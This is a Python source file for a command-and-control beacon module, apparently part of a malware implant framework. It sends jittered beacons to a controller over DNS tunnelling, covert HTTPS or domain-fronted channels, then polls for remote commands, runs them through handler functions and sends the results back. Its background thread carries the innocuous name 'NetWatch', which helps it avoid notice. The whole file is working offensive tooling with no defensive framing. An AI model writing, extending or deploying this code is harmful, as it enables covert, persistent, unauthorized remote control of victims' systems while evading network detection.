"""C2 beacon loop — periodic beacon + command polling over covert channels."""

from __future__ import annotations

import json
import logging
import random
import threading
import time
from collections.abc import Callable
from typing import Any

logger = logging.getLogger(__name__)


class C2Beacon:
    """Periodic beacon/command loop for the configured C2 channel."""

    def __init__(
        self,
        config: dict[str, Any],
        command_handlers: Callable[[], dict[str, Callable[[dict[str, Any]], dict[str, Any]]]]
        | dict[str, Callable[[dict[str, Any]], dict[str, Any]]]
        | None = None,
        agent_id: str = "",
    ) -> None:
        self._config = config or {}
        c2_cfg = self._config.get("c2", {}) or {}
        self._method = str(c2_cfg.get("method", "dns")).lower()
        self._interval = float(c2_cfg.get("interval_seconds", 60))
        self._jitter = float(c2_cfg.get("jitter", 0.2))
        self._agent_id = agent_id or str(
            self._config.get("agent_id", "") or self._config.get("payload_id", "") or "agent"
        )
        self._handlers = command_handlers
        self._channel: Any = None
        self._stop_event = threading.Event()
        self._thread: threading.Thread | None = None
        self._last_error = ""
        self._beacons_sent = 0
        self._commands_processed = 0
        self._lock = threading.Lock()
        self._init_channel()

    # ------------------------------------------------------------------

    def _init_channel(self) -> None:
        c2_cfg = self._config.get("c2", {}) or {}
        method_cfg = dict(c2_cfg.get(self._method, {}) or {})
        method_cfg.setdefault("agent_id", self._agent_id)
        if self._method == "dns":
            from c2.dns_tunnel import DNSTunnel

            self._channel = DNSTunnel(method_cfg)
        elif self._method == "https_covert":
            from c2.https_covert import HTTPSCovertChannel

            self._channel = HTTPSCovertChannel(method_cfg)
        elif self._method == "domain_fronting":
            from c2.domain_fronting import DomainFrontedTransport

            method_cfg.setdefault("timeout", min(60, max(5, int(self._interval))))
            self._channel = DomainFrontedTransport(method_cfg)
        else:
            raise ValueError(f"Unknown C2 method: {self._method}")

    def _resolve_handlers(self) -> dict[str, Callable[[dict[str, Any]], dict[str, Any]]]:
        if callable(self._handlers):
            try:
                result = self._handlers()
                return result if isinstance(result, dict) else {}
            except Exception:
                return {}
        return self._handlers if isinstance(self._handlers, dict) else {}

    # ------------------------------------------------------------------

    def send_beacon(self) -> bool:
        """Send a single beacon on the configured channel."""
        try:
            if self._method == "domain_fronting":
                payload = json.dumps(
                    {"type": "beacon", "agent_id": self._agent_id, "ts": time.time()}
                ).encode("utf-8")
                ok = bool(self._channel.send(payload, {"content_type": "application/json"}))
            else:
                ok = bool(self._channel.send_beacon())
            with self._lock:
                if ok:
                    self._beacons_sent += 1
                else:
                    self._last_error = "beacon send failed"
            return ok
        except Exception as exc:
            logger.warning("C2 beacon send failed: %s", exc)
            self._last_error = str(exc)
            return False

    def poll_commands(self) -> list[Any]:
        if self._method == "domain_fronting" or not hasattr(self._channel, "poll_commands"):
            return []
        try:
            return list(self._channel.poll_commands() or [])
        except Exception as exc:
            logger.debug("C2 command poll failed: %s", exc)
            self._last_error = str(exc)
            return []

    def _process_commands(self, commands: list[Any]) -> None:
        handlers = self._resolve_handlers()
        for msg in commands:
            payload = getattr(msg, "payload", None) or {}
            if not isinstance(payload, dict):
                continue
            action = payload.get("action") or payload.get("type")
            if not action:
                continue
            params = payload.get("parameters") or payload.get("params") or {}
            command_id = payload.get("command_id") or getattr(msg, "msg_id", "")
            handler = handlers.get(str(action))
            success = False
            result: dict[str, Any] = {}
            error: str | None = None
            if handler is not None:
                try:
                    result = handler(params if isinstance(params, dict) else {})
                    if isinstance(result, dict) and result.get("error"):
                        error = str(result.get("error"))
                    else:
                        success = True
                except Exception as exc:
                    error = str(exc)
            else:
                error = f"Unknown action: {action}"

            response = {"success": success, "result": result, "error": error}
            try:
                if hasattr(self._channel, "send_response"):
                    self._channel.send_response(str(command_id), response)
                elif hasattr(self._channel, "send_data"):
                    self._channel.send_data(
                        json.dumps(response).encode("utf-8"), "command_response"
                    )
                elif self._method == "domain_fronting":
                    self._channel.send(
                        json.dumps({"command_id": command_id, **response}).encode("utf-8"),
                        {"content_type": "application/json"},
                    )
            except Exception as exc:
                logger.debug("C2 command response send failed: %s", exc)
            with self._lock:
                self._commands_processed += 1

    def run_once(self) -> None:
        """Execute one beacon + command poll cycle."""
        self.send_beacon()
        self._process_commands(self.poll_commands())

    def _next_wait(self) -> float:
        if self._jitter <= 0:
            return max(0.01, self._interval)
        low = self._interval * (1.0 - self._jitter)
        high = self._interval * (1.0 + self._jitter)
        return max(0.01, random.uniform(low, high))

    def _loop(self) -> None:
        while not self._stop_event.is_set():
            try:
                self.run_once()
            except Exception as exc:
                logger.warning("C2 beacon cycle failed: %s", exc)
                self._last_error = str(exc)
            self._stop_event.wait(self._next_wait())

    def start(self) -> None:
        if self._thread is not None and self._thread.is_alive():
            return
        self._stop_event.clear()
        self._thread = threading.Thread(target=self._loop, name="NetWatch", daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop_event.set()
        if self._thread is not None and self._thread.is_alive():
            self._thread.join(timeout=10)
        self._thread = None
        if self._channel is not None:
            try:
                if hasattr(self._channel, "stop"):
                    self._channel.stop()
                elif hasattr(self._channel, "disconnect"):
                    self._channel.disconnect()
            except Exception:
                pass

    def get_status(self) -> dict[str, Any]:
        with self._lock:
            beacons = self._beacons_sent
            commands = self._commands_processed
        return {
            "enabled": True,
            "method": self._method,
            "interval_seconds": self._interval,
            "running": self._thread is not None and self._thread.is_alive(),
            "beacons_sent": beacons,
            "commands_processed": commands,
            "last_error": self._last_error,
        }
